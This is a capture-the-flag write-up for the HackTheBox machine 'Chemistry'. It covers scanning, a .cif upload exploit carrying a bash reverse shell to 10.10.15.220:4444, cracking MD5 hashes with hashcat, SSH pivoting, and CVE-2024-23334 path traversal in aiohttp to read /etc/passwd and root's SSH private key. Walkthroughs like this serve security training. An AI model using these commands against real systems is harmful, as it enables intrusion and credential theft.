
# CHEMISTRY

Let's map the IP to a hostname

![echo '10.129.231.170 chemistry.htb' | sudo tee -a /etc/hosts](./immagini/1-hostname.png)

With an nmap scan we find port 22 and port 5000 with a web service

![nmap -sVC -oN scan.nmap chemistry.htb](./immagini/2-nmap.png)

On this website we can register and upload .cif files (Crystallographic Information Framework), which are files used to store information about crystal structures, used in scientific contexts. We can download one and see if it works

![](./immagini/3_1-dashboard.png)\
![](./immagini/3_2-uploaded-file.png)

Looking for exploits for these files, we find one on ExploitDB: we need to add the last 3 lines to the .cif file. The reverse shell we found doesn't work, but trying others we manage to find the right one

![](./immagini/4_1-exploitDB.png)\
![/bin/bash -c \'sh -i >& /dev/tcp/10.10.15.220/4444 0>&1\'](./immagini/4_2-cif-file.png)

Now we can upload the file, listen on the chosen port and, by clicking 'view', we get a reverse shell. Once inside, we find the database, which contains some credentials

![](./immagini/5_1-loaded-file.png)\
![nc -lnvp 4444](./immagini/5_2-rev-shell.png)

We save the credentials in a file and try to crack the MD5 password hashes with hashcat, finding 5 of them

![](./immagini/6_1-credentials.png)\
![hashcat -m0 cred --username /usr/share/wordlists/rockyou.txt](./immagini/6_2-psw.png)

We try the credentials we found to log in with SSH, and the only valid ones are those of the user rosa; from here we can get the first flag

![ssh rosa@chemistry.htb](./immagini/7-user-flag.png)

Looking at the services on this machine we find one on port 8080, local only, with an HTTP service

![ss -tulnp](./immagini/8-socket-http.png)

We do a port forwarding with SSH to see this web page on our machine, on port 80. The site shows a list of services but, searching them for information about the target, we don't find anything

![ssh -L 80:127.0.0.1:8080 rosa@chemistry.htb](./immagini/9_1-portforwarding.png)\
![](./immagini/9_2-web-page.png)

So we analyze the page with whatweb and see that it uses the Python library aiohttp version 3.9.1. Searching online for vulnerabilities for this library at this version, we see that it is vulnerable to CVE-2024-23334, a path traversal

![whatweb http://localhost](./immagini/10-whatweb.png)

This path traversal needs a directory to start from and, looking at the site's files, we see there is an assets folder, so we will start from that

![](./immagini/11_1-site.png)

We find an exploit on GitHub already set up for the directory we are interested in

![](./immagini/11_2-github.png)

We clone the project to our machine, open a web server with Python to download it onto the target, run it and find the vulnerable URL

![./lfi_aiohttp.sh /etc/passwd](./immagini/12-find-exploit.png)

Browsing the filesystem we notice that we can enter /root, so we take its SSH key, copy it and use it to connect to the target in order to get the last flag

![./lfi_aiohttp.sh /root/.ssh/id_rsa](./immagini/13-root-flag.png)
